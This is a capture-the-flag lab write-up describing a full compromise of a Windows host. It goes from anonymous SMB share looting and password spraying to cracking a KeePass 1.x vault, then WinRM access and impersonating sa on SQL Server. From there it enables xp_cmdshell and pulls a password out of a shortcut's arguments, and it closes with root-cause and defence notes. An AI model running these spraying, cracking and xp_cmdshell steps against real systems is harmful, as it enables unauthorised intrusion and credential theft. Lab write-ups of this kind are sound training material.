# New Hire (Easy) - Windows / SMB loot -> KeePass -> MSSQL sa-impersonation

**HackSmarter lab:** https://www.hacksmarter.org/courses/1b2c3202-4d4f-4d4d-98ec-f7dd9c873c52/take

> **Path:** an open HR share leaks a shared onboarding password and the new-hire naming convention. Spraying it finds a live account, whose IT share holds a KeePass vault. Cracking the vault gives a WinRM user who can impersonate `sa` on a localhost-only SQL Server; the SQL service runs as the `sysadmin` account, so `xp_cmdshell` reads a shortcut in sysadmin's Documents whose Arguments field holds the scored password.
> The scored answer is the sysadmin user's password. Credentials below rotate per deployment; the method is the point.

## Recon

```
$ nmap -Pn -p135,139,445,1433,3389,5985 $T
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
5985/tcp open  wsman
```

1433 (MSSQL) is **not** reachable from the network - it is bound to localhost. Standalone box (`domain:<HOST>` == the hostname), so every account is local.

## 1. Anonymous SMB -> onboarding creds + naming convention

```
$ nxc smb $T -u '' -p '' --shares        # HR share readable anonymously
$ smbclient -N //$T/HR -c 'prompt off; recurse on; mget *'
```

- `employees.eml` -> a temporary onboarding password (shared across new hires) and a `From:` header naming Fred Green.
- `New_Employees.pdf` -> four new-hire names. Convention is `firstname.lastname` (alvin.glein, jen.daya, tim.torner, jose.castillo); plus fred.green from the email header.

## 2. Spray the temp password to find live accounts

```
$ nxc smb $T -u users.txt -p '<temp-onboarding-pw>' --continue-on-success
```

`(Guest)` next to a hit means the auth actually failed (guest fallback). Real hits: **tim.torner** and jose.castillo. fred.green fails - that account already rotated its password.

## 3. Loot the IT share as tim.torner -> KeePass vault

```
$ nxc smb $T -u tim.torner -p '<temp-onboarding-pw>' --shares
$ smbclient //$T/IT -U tim.torner ...        # pull Database.kdb (KeePass 1.x, ~2 KB)
```

## 4. Crack and open the KeePass 1.x (.kdb) vault

`.kdb` is KeePass **1.x**, not `.kdbx` (2.x). This matters twice:

```
$ keepass2john Database.kdb > kp.hash
$ hashcat -m 13400 kp.hash rockyou.txt
#   -> "Salt-value exception"   (mode 13400 mis-parses the v1 field layout)
$ john --format=keepass --wordlist=rockyou.txt kp.hash
$ john --show --format=keepass kp.hash
Database.kdb:<keepass-master>                                  # master password
```

`keepassxc-cli` cannot read v1. `kpcli` reads both; pipe-driving it breaks after the password prompt, so drive it with `expect`:

```
spawn kpcli --kdb=Database.kdb --readonly
expect "master password:"; send "<keepass-master>\r"
expect "kpcli:/>";        send "cd /General/Windows\r"
expect "Windows>";        send "show -f 1\r"   # legacyadmin : <pw>
expect "Windows>";        send "show -f 2\r"   # Fred Green : <pw>
```

Entry "Fred Green" gives fred.green's real (rotated) password.

## 5. fred.green over WinRM -> MSSQL, impersonate sa

```
$ nxc winrm $T -u fred.green -p '<fred-pw>'
<HOST>\fred.green  (Pwn3d!)
```

`Pwn3d!` here only means WinRM exec - fred.green's remote token is UAC-filtered (medium integrity), so it is denied the sysadmin profile and the admin shares. 1433 is localhost-only, so rather than tunnel, drive MSSQL **locally** with fred.green's own token via `System.Data.SqlClient` and `Integrated Security=True`:

```sql
-- same open connection, so the impersonation context persists:
SELECT SYSTEM_USER;                         -- <HOST>\fred.green
SELECT IS_SRVROLEMEMBER('sysadmin');        -- 0
EXECUTE AS LOGIN='sa';
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin');   -- sa | 1   (IMPERSONATE on sa)
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';                  -- <host>\sysadmin  (service account!)
```

The SQL Server service runs **as the `sysadmin` user**, so `xp_cmdshell` inherits sysadmin's file access.

## 6. Read the sysadmin shortcut -> the scored password

```sql
EXEC xp_cmdshell 'dir /b "C:\Users\sysadmin.<HOST>\Documents"';   -- ssh.lnk
-- copy to a world-readable path and fetch it over the fred.green foothold
EXEC xp_cmdshell 'copy /Y "C:\Users\sysadmin.<HOST>\Documents\ssh.lnk" C:\Windows\Temp\s.lnk';
EXEC xp_cmdshell 'icacls C:\Windows\Temp\s.lnk /grant Everyone:(R)';
```

Parse the `.lnk` offline (a shortcut's Arguments field is a classic cleartext-cred stash a GUI hides):

```
$ pwsh -c "(New-Object -ComObject WScript.Shell).CreateShortcut('ssh.lnk').Arguments"
Target     : C:\Windows\System32\OpenSSH\ssh.exe
Arguments  : admin@<host> -p <sysadmin-pw>
[!] embedded secrets:
    (ssh/mysql -p <password>) <sysadmin-pw>
```

Windows' own `WScript.Shell.CreateShortcut($f).Arguments` returns the byte-identical string. The token after `-p` is the sysadmin password (verified: `sysadmin : <sysadmin-pw>` authenticates over SMB and WinRM Pwn3d!).

## Why it works / root cause

- **Open HR/onboarding share** stages a shared temp password and the exact username format - recon and an initial spray in one.
- **Shared onboarding password not reset everywhere** - one spray separates live accounts from the ones already rotated.
- **A looted KeePass vault is a credential multiplier** - and legacy `.kdb` needs john + kpcli, not the hashcat/keepassxc path muscle-memory reaches for.
- **`GRANT IMPERSONATE ON LOGIN::sa`** turns a low-priv SQL login into full sysadmin. **`xp_cmdshell` runs as the SQL service account**, so a service running as a privileged named user hands you that user's file access.
- **Credentials baked into a `.lnk` Arguments field** sit in cleartext on disk.

## Defence

- No anonymous SMB; never stage credentials or PII on an open share. Force a password change on first logon so sprayed temp passwords die immediately.
- Store the KeePass master out of band; do not drop vaults on shared file shares.
- Never `GRANT IMPERSONATE ON LOGIN::sa`; keep `xp_cmdshell` disabled; run SQL Server under a low-privilege virtual/service account, never a human admin account.
- Do not store passwords in shortcut arguments, scripts, or scheduled-task command lines.
